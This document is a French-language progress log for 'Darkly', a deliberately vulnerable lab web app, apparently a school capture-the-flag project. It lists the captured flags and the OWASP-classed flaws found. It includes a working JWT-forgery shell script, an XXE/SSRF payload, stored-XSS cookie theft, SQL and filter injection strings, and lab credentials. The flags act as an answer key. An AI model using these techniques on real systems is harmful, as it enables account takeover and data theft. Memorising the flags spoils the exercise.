# Récap Darkly — flags & failles

Suivi vivant. Objectif projet : **10 flags** et **15 failles distinctes**.
État au 2026-12-16 : **10 flags / 10 ✅** — tous les flags capturés.

| | Obtenu | Objectif | Reste |
|---|---|---|---|
| Flags | 10 | 10 | 0 ✅ |
| Failles distinctes | 15+ | 15 | 0 |

---

## ✅ Flags obtenus (10/10)

| # | Dossier | Flag |
|---|---|---|
| 1 | `change_Password_flag` | `FLAG{r3s3t_t0k3n_w4s_just_md5_lol}` |
| 2 | `private_note_flag` | `FLAG{1d0r_ur_pr0f1l3_1s_m1n3}` |
| 3 | `sub_profile_flag` | `FLAG{md5_1s_4_n4m3pl4t3_n0t_4_l0ck}` |
| 4 | `upgrade_role_flag` | `FLAG{just_p4tch_y0ur_0wn_r0l3_lol}` |
| 5 | `upload_flag` | `FLAG{unr3str1ct3d_upl0ad_g0_brrr}` |
| 6 | `XXE_flag` | `FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}` |
| 7 | `path_traversal_flag` | `FLAG{d0t_d0t_sl4sh_4ll_th3_w4y_d0wn}` |
| 8 | `xss_stored_flag` | `FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}` |
| 9 | `pocketbase_flag` | `FLAG{th3_und3rsc0r3_sl4sh_kn0ws_th3_w4y}` |
| 10 | `csrf_flag` | `FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}` |

> ✅ **10/10 — complet.** 10e flag = CSRF : `POST /profile/me/settings` avec `Origin`
> d'un autre site (aucun token anti-CSRF ni vérif d'origine).

## ✅ Failles distinctes (15)

| # | Faille | Catégorie OWASP | Dossier(s) |
|---|---|---|---|
| 1 | Token reset = md5(email), prévisible | Auth failure | change_Password |
| 2 | Token reset renvoyé au client (header `location`) | Broken Auth | change_Password |
| 3 | Note « privée » affichée sur le profil | Broken Access Control (IDOR) | private_note |
| 4 | `/api/grades?student=` sans contrôle de droits | Broken Access Control (IDOR) | sub_profile |
| 5 | `role` modifiable par le client (PATCH profile) | Broken Access Control (Mass Assignment) | upgrade_role |
| 6 | `/api/docs-internal` exposé sans contrôle staff | Security Misconfiguration | upgrade_role + sub_profile (**compte 1×**) |
| 7 | Upload sans vérif extension/type | Insecure Design | upload |
| 8 | Commentaires sensibles laissés dans le HTML (endpoints internes, indices) | Information Disclosure | upgrade_role + sub_profile + upload (**compte 1×**) |
| 9 | Secret JWT exposé (`42network` dans un commentaire HTML) → JWT forgeable, usurpation de n'importe quel compte (staff/god) | Identification & Auth Failures / Cryptographic Failures | (dossier `jwt_forge_flag/` à créer) |
| 10 | XXE sur `/agenda/import` (parser xml.etree, entités externes activées) → lit `/internal/config` | XML External Entity (XXE) | (dossier `xxe_flag/` à créer) |
| 11 | `/projects/download?file=` concatène le chemin sans sanitation → `../` lit des fichiers internes (`data/private_notes.txt`) | Path Traversal (Broken Access Control) | path_traversal |
| 12 | `/backup` fuite des en-têtes internes (`x-backup-dest`, `x-backup-exclude`, `x-pocketbase`, `x-42-internal`) → donne la cible `data/private_notes.txt` | Information Disclosure (via headers HTTP) | path_traversal |
| 13 | XSS **stocké** sur `/forum/new` (champ `content`, aussi commentaires) réfléchi sans échappement → exécuté par le **bot modérateur** (HeadlessChrome) qui ouvre chaque thread | Cross-Site Scripting (stored) | xss_stored |
| 14 | `/api/collect?c=` = **log d'exfil ouvert** (endpoint debug de wil) : logge tout `?c=` et le ressort sur `GET /api/collect` → canal de vol du cookie `flag` du bot | Security Misconfiguration | xss_stored |
| 15 | `POST /profile/me/settings` **sans token anti-CSRF ni vérif `Origin`/`Referer`** → requête cross-site acceptée (cookie non `SameSite`) | Cross-Site Request Forgery (CSRF) | csrf_flag |

> ⚠️ Les failles 6 et 8 sont citées dans plusieurs dossiers mais chacune est **un seul bug** → comptées une fois.
> ⚠️ Ne pas confondre la faille 8 (commentaires HTML) avec les **headers de debug** (à faire) : autre info disclosure, via les en-têtes HTTP.
> ⚠️ Faille 9 : le JWT forgé **n'a pas de flag propre** sur le dashboard (voir Découvertes). Mais c'est une vraie faille + c'est l'outil pour la suite. La XXE (faille 10) a SON flag.

---

## ⏳ À faire (repéré dans notes_flags.md)

Les 5 premières lignes amènent à 10 flags ; l'ensemble dépasse 15 failles.

| Cible | Flag ? | Faille(s) | Statut |
|---|---|---|---|
| XXE sur `/agenda/import` → `/internal/config` | **FAIT** | XML External Entity | [x] flag pris, dossier à créer |
| JWT forgé (clé `42network`) → god | **FAIT** | Secret JWT exposé | [x] forge OK, pas de flag propre, dossier faille à créer |
| **PocketBase admin** `:8090/_/` (creds via XXE) | probable | Creds admin exposés | [ ] **priorité demain** |
| XSS **stocké** (post forum) → bot modérateur → exfil `/api/collect?c=` | **FAIT** | XSS stored + open exfil log | [x] flag + dossier xss_stored_flag OK |
| XSS **reflected** (newsletter) | oui | XSS reflected | [ ] (reste à faire, l'autre moitié) |
| Newsletter : injection SQL (`' OR 1=1--`) | oui | SQL/NoSQL injection | [ ] (commentaire wil le confirme) |
| Open redirect `/redirect?next=...` | ? | Open Redirect | [ ] |
| Path traversal (`/projects/download?file=../../data/private_notes.txt`) | **FAIT** | Path Traversal + fuite headers /backup | [x] flag + dossier path_traversal_flag OK |
| PocketBase injection (`student="42"||"42"="42"`) | oui | Injection filtre | [ ] |
| CSRF sur `/profile/me/settings` | — | CSRF (pas de token) | [ ] |
| Headers de debug activés (home) | — | Information Disclosure / Misconfig | [ ] |
| Cookie session `httponly=false` | — | Session mal protégée (vol via XSS) | [ ] |
| DDoS possible | — | Absence de rate-limiting | [ ] |
| Brute force jdoe (hydra) | — | MDP faible (méthode « prévue ») | [ ] |

---

---

## 🔎 Découvertes — session 2026-12-10 (à relire en reprenant)

### A. Secret JWT = `42network` (fuité en clair)
- Dans le **DEPLOY LOG** (commentaire HTML de la home) :
  `v1.2.0 — sophie — jwt secret was "42". wil changed it to "42network".`
- Vérifié hors-ligne : re-signer le token de benjamin avec `42network` redonne EXACTEMENT
  la même signature → clé confirmée. Algo = **HS256**.

### B. Forger un JWT (n'importe quel compte, jusqu'à god)
Structure d'un token = `base64url(header).base64url(payload).signature`
- header (fixe, identique pour tous) : `{"alg":"HS256","typ":"JWT"}`
- payload : `{"sub":...,"login":...,"role":...,"exp":<timestamp unix futur>}`
- signature : `HMAC-SHA256(header.payload, "42network")` encodé base64url

Recette openssl (marche, testée) :
```bash
KEY="42network"; EXP=$(( $(date +%s) + 31536000 ))
b64url(){ openssl base64 -A | tr '+/' '-_' | tr -d '='; }
H=$(printf '%s' '{"alg":"HS256","typ":"JWT"}' | b64url)
P=$(printf '%s' "{\"sub\":\"2na6hw2z9p1yosj\",\"login\":\"emilie\",\"role\":\"god\",\"exp\":$EXP}" | b64url)
S=$(printf '%s' "$H.$P" | openssl dgst -sha256 -hmac "$KEY" -binary | b64url)
JWT="$H.$P.$S"
curl -b "session=$JWT" http://localhost:4942/staff/dashboard
```
Ou sur **jwt.io** onglet **Encoder** : header + payload + secret `42network` → token signé.
Poser le cookie dans le navigateur : `document.cookie="session=<JWT>; path=/"; location.reload();`

### C. ⚠️ IMPORTANT : le rôle du JWT ne gate (presque) RIEN
Testé en forgeant visitor/student/cadet/staff/god : `/staff`, `/staff/dashboard`, `/agenda`,
`/agenda/import`, `/newsletter`, `/forum`, `/projects`, `/api/users` → **TOUS 200 pour tous les
rôles**, et `/staff/dashboard` renvoie le MÊME flag cadet (`just_p4tch...`) même en visitor.
→ Donc **pas de « flag par rang » sur ces pages HTML** ; le panneau Access level est cosmétique.
→ La XXE (`/agenda/import`) marche aussi **sans être god** (même en cadet). Forger le god n'était
  PAS nécessaire pour la XXE (erreur d'analyse corrigée).
→ TODO demain : revérifier dans le **sujet PDF** ce que « un flag par rang » veut dire
  (peut-être via PocketBase, ou un autre mécanisme). cf. `utils/darkly_subject.pdf`.

### D. XXE sur /agenda/import  → flag `FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}`
- Endpoint : `POST /agenda/import`, multipart, champ `file` (upload XML).
- Format attendu : `<agenda><event><title>..</title><date>..</date></event></agenda>`.
  Le `<title>` est **réfléchi** dans le tableau "Imported events" → point de sortie.
- `file://` ne marche PAS (entité externe fichier ignorée). `http://` marche (XXE→SSRF).
- Payload qui a sorti le flag :
```xml
<?xml version="1.0"?>
<!DOCTYPE agenda [ <!ENTITY xxe SYSTEM "http://127.0.0.1:4942/internal/config"> ]>
<agenda><event><title>&xxe;</title><date>2026-12-10</date></event></agenda>
```

### E. Contenu de /internal/config (obtenu via la XXE)
```json
{"jwt_secret":"42network","pb_admin_email":"admin@42network.local",
 "pb_admin_password":"Darkly42Admin!","app_version":"1.0.0",
 "campus":"wilcity","darkly_flag":"FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}"}
```
→ **Creds admin PocketBase** : `admin@42network.local` / `Darkly42Admin!`

### F. Autres pistes repérées en god (nouveaux commentaires / liens)
- Newsletter : commentaire `someone subscribed "' OR 1=1--@evil.com"` → **SQL injection** à tester.
- Forum : `fix the XSS in the forum comments` → **XSS stocké**.
- `/redirect?next=https://...` → **open redirect** à tester.
- `/api/users` (accessible à tous) expose emails + **hash de mdp** (wil `016e483f…`, sophie `8158c9a4…`).
- Cookie session `httponly=false` ; headers de debug « à retirer avant v1.4 ».

---

## 🎯 Reprendre demain — par ordre de priorité
1. **PocketBase admin** : http://localhost:8090/_/  login `admin@42network.local` / `Darkly42Admin!`
   → explorer les collections (users, grades, flags ?) — probable flag.
2. **Packager les 2 dossiers manquants** : `xxe_flag/` (flag pris) + `jwt_forge_flag/` (faille).
3. Relire le **sujet PDF** pour « flag par rang » (`utils/darkly_subject.pdf`).
4. XSS forum (stocké) + injection SQL newsletter.
5. Path traversal (`download.file`/backup), open redirect, CSRF settings, PocketBase injection.

---

## Rappels infra
- **VM courante : `Darkly_clean`** (réimportée de l'OVA le 11/12 ; l'ancienne `Darkly_v2`
  s'était figée et ne redémarrait plus). Site : http://localhost:4942 — PocketBase 8090 — SSH 2222.
- **Si la VM se fige** : NE PAS faire `controlvm reset` (ça l'a coincée au boot le 10/12).
  Faire plutôt **extinction + démarrage à froid** :
  `VBoxManage controlvm Darkly_clean poweroff` puis `VBoxManage startvm Darkly_clean --type gui`.
- **Ce qui fige la VM** : `/`, `/internal/config`, `/openapi.json`, `/docs` (pendent et saturent
  les workers uvicorn). Curl OK mais UNE requête à la fois, jamais en rafale/boucle.
- OVA d'origine : C:\Users\elodie\Downloads\Darkly_v2.ova
- **Login OS de la VM** (SSH) : `darkly` / `darkly42` (vu dans la description de l'OVA).
- **Auth site** : pas de mot de passe connu sur VM neuve → forger le cookie de session
  (JWT HS256 signé `42network`). Ex. benjamin sub=`8l16vboi47dmand`. Comptes : `utils/notes_flags.md`.
- Chemin VBoxManage : `C:\Program Files\Oracle\VirtualBox\VBoxManage.exe`
